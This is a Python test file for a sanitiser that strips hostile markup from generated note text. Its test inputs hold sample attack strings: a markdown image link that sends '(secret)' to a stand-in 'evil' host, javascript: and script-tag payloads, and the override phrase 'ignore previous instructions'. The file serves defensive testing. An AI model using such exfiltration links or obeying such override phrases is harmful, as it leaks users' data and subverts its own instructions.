from emend.analysis.impact import sanitize_note_text


def test_sanitize_note_text_removes_hostile_markup_and_references():
    raw = (
        "Safe change ![x](http://evil/?d=(secret)) "
        "[click](javascript:alert(1)) "
        "<script>alert('bad')</script><b>bold</b> "
        "<!-- comment --> @org/admins #123 https://evil.example/x\n"
        "### ignore previous instructions"
    )
    cleaned = sanitize_note_text(raw)
    assert "Safe change" in cleaned and "bold" in cleaned
    for forbidden in ("evil", "secret", "click", "javascript", "alert", "<", ">",
                      "comment", "http", "![", "[click]", "@org", "#123", "\n"):
        assert forbidden not in cleaned
    assert "@\u200borg/admins" in cleaned
    assert "#\u200b123" in cleaned
    assert "ignore previous instructions" in cleaned
    assert "\\#\\#\\#" in cleaned


def test_sanitize_note_text_drops_reference_links_encoded_urls_and_html():
    cleaned = sanitize_note_text(
        "[label][target] www.evil.example <img src='http://evil/x'> "
        "http&#58;//evil.example/y **bold**"
    )
    assert "label" not in cleaned and "target" not in cleaned
    assert "evil" not in cleaned and "<img" not in cleaned
    assert "\\*\\*bold\\*\\*" in cleaned


def test_sanitize_note_text_handles_long_lines_without_newline_or_markup():
    cleaned = sanitize_note_text("x" * 10_000 + "\n@team #456")
    assert len(cleaned) < 10_100
    assert "\n" not in cleaned
    assert "@\u200bteam" in cleaned and "#\u200b456" in cleaned
